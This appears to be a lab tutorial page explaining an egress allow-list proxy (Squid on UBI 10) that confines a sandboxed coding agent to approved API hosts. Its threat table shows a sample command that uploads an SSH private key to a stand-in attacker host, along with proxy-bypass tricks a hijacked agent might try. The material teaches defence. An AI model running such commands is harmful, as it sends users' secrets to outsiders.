# Egress Allow-list Proxy

In scenario 17, `--network none` made exfiltration impossible, but a coding agent has
to reach its model API (`api.anthropic.com`, `api.openai.com`) and usually a package
registry. The answer is a **doorman with a guest list**:

```
          sandbox-internal  (--internal: no gateway, no NAT, no outside DNS)
   ┌────────────────────┐            ┌─────────────────────┐   sandbox-egress
   │  sandboxed-agent   │──:3128────▶│    egress-proxy     │─────────────────▶ internet
   │  HTTPS_PROXY=...   │            │ squid + allow-list  │   (normal bridge)
   └────────────────────┘            └─────────────────────┘
            │  direct connection: no route, no DNS
            ✗
```

- The agent sits **only** on an `--internal` network, which has no route out. The proxy
  is the one container attached to both networks.
- For HTTPS, the agent sends `CONNECT api.anthropic.com:443` to the proxy. Squid checks
  the hostname against the allow-list. If the name is listed, Squid opens a tunnel and
  copies encrypted bytes. If not, it answers **403**. Squid never decrypts anything, so
  there are no certificates to manage. The flip side is that it filters by **domain**,
  not by URL.
- Every request, allowed or denied, appears in the proxy log: you get an audit trail.

| Without the doorman, a hijacked agent could... | With it |
|-----------------------------------------------|---------|
| `curl -d @~/.ssh/id_ed25519 https://evil.example` | 403 from the proxy, logged |
| bypass the proxy: `curl --noproxy '*' ...` | no DNS and no route on the internal network |
| call a hard-coded IP | unreachable, same reason |
| `git push` your code to its own repo | only if you put that host on the list: keep the list short |

Squid comes from the free UBI 10 AppStream repo, so you build the doorman yourself from
`registry.access.redhat.com/ubi10/ubi-minimal`. No third-party proxy image is needed.

Your working directory is `/root/labs/18`.
